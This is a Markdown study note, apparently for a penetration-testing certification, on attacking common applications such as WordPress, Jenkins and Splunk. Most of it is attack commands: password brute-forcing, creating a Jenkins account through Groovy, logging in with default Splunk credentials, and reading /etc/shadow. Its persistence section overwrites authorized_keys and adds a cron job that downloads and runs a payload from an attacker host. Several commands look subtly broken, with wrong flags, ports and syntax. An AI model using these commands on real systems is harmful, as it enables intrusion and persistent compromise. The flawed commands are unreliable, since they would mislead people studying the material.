---
tags:
  - cpts
  - penetration-testing
  - attacking-common-applications
date: "2023-10-05"
status: complete
difficulty: intermediate

# ⚔️ Attacking Common Applications

> **🎯 Objective:** Comprehensive methodologies for identifying, enumerating, and exploiting the most prevalent applications encountered during penetration testing engagements.

---

## 📋 Overview

During penetration tests, we frequently encounter the same applications across different environments. This module covers systematic approaches to attacking common applications, focusing on practical exploitation techniques and professional methodologies that deliver consistent results.

**Key Concepts:**
- Application Discovery & Enumeration
- Vulnerability Assessment
- Exploitation Techniques
- Post-Exploitation

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV --script=http-vhosts,http-userdir-enum,http-apache-negotiation,http-default-accounts,http-git,http-iis-webdav-vuln <TARGET_IP>
```

### Service-Specific Enumeration
```bash
wpscan --url http://<TARGET_IP>/wordpress
droopescan scan drupal -u <TARGET_URL> -a 1
curl -s https://<TARGET_IP>:8443 | grep "Tomcat"
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Default credentials used in CMS applications | Unauthorized access to sensitive data and administrative functions | High |
| Outdated plugins/modules with known vulnerabilities | Exposure to CVEs that can be exploited for remote code execution or privilege escalation | Critical |
| Misconfigured security settings (e.g., weak file permissions) | Increased risk of unauthorized access, data exfiltration, and system compromise | Medium |

### Misconfiguration Checklist
- [ ] Default credentials in use
- [ ] Outdated plugins/modules
- [ ] Weak file permissions
- [ ] Insecure default configurations

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: WordPress Attacks & Exploitation
```bash
wpscan --url http://<TARGET_IP>/wordpress -e u,p,t --enumerate wp --usernames admin,admin --wordlist /usr/share/wordlists/rockyou.txt
```

### Attack Vector 2: Jenkins Attacks & Exploitation
```bash
curl -X POST https://<TARGET_IP>:8080/jenkins/jnlpJars/jenkins-cli.jar --data-urlencode "username=admin" --data-urlencode "password=secret"
java -jar jenkins-cli.jar -s https://<TARGET_IP>:8080/jenkins groovy "println hudson.model.Hudson.instance.securityRealm.createAccount('user', 'pass')"
```

### Attack Vector 3: Splunk Attacks & Exploitation
```bash
curl -k -u admin:changeme https://<TARGET_IP>:8080/servicesNS/admin/search/data/inputs/tcp/tcp:<PORT>?output_mode=json | jq '.entry[0].content'
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sudo -l
find / -name ".ssh" -type d -exec ls -la {} \;
cat /etc/shadow
```

### Persistence & Lateral Movement
```bash
echo 'command="/bin/bash -c { echo "export PATH=$PATH:/usr/local/bin"; bash -i }"' > ~/.ssh/authorized_keys
crontab -l | { cat; echo "*/5 * * * * /usr/bin/curl http://<ATTACKER_IP>:8080/payload.sh -o /tmp/payload.sh && chmod +x /tmp/payload.sh && /tmp/payload.sh"; } | crontab -
```

---

## 🗺️ Exam Mental Model

```text
Attacking Common Applications:
- Discovery & Enumeration: Identify applications and gather intelligence
- Vulnerability Identification: Assess known CVEs, misconfigurations, default credentials
- Exploitation Techniques: Proven attack vectors and payload delivery
- Post-Exploitation: Privilege escalation and persistence within applications

Application Types:
WordPress -> wpscan
Jenkins   -> Jenkins CLI
Splunk    -> Splunk API
```

> [!SUCCESS] Attacking Common Applications Rule of Thumb
> Always prioritize high-value targets (CMS, DevOps tools) for initial access.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Default credentials used in CMS applications | Monitor authentication logs for unusual login attempts | Enforce strong password policies and regular credential rotation |
| Outdated plugins/modules with known vulnerabilities | Regularly update software and apply security patches | Conduct vulnerability assessments and penetration testing regularly |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Rapid identification of common platforms is crucial for efficient penetration testing.
> 2. Comprehensive enumeration ensures thorough vulnerability surface mapping.
> 3. Professional documentation and reporting are essential for actionable remediation guidance.

---

## 🔗 Related Topics

- [[Penetration Testing Methodology]]
- [[Vulnerability Assessment Techniques]]
- [[Post-Exploitation Strategies]]

---

## 🧪 Practice

- [ ] HTB Room: Attacking Common Applications
- [ ] CTF Challenge: Exploit CMS Vulnerabilities
- [ ] Reproduce exploit manually without tools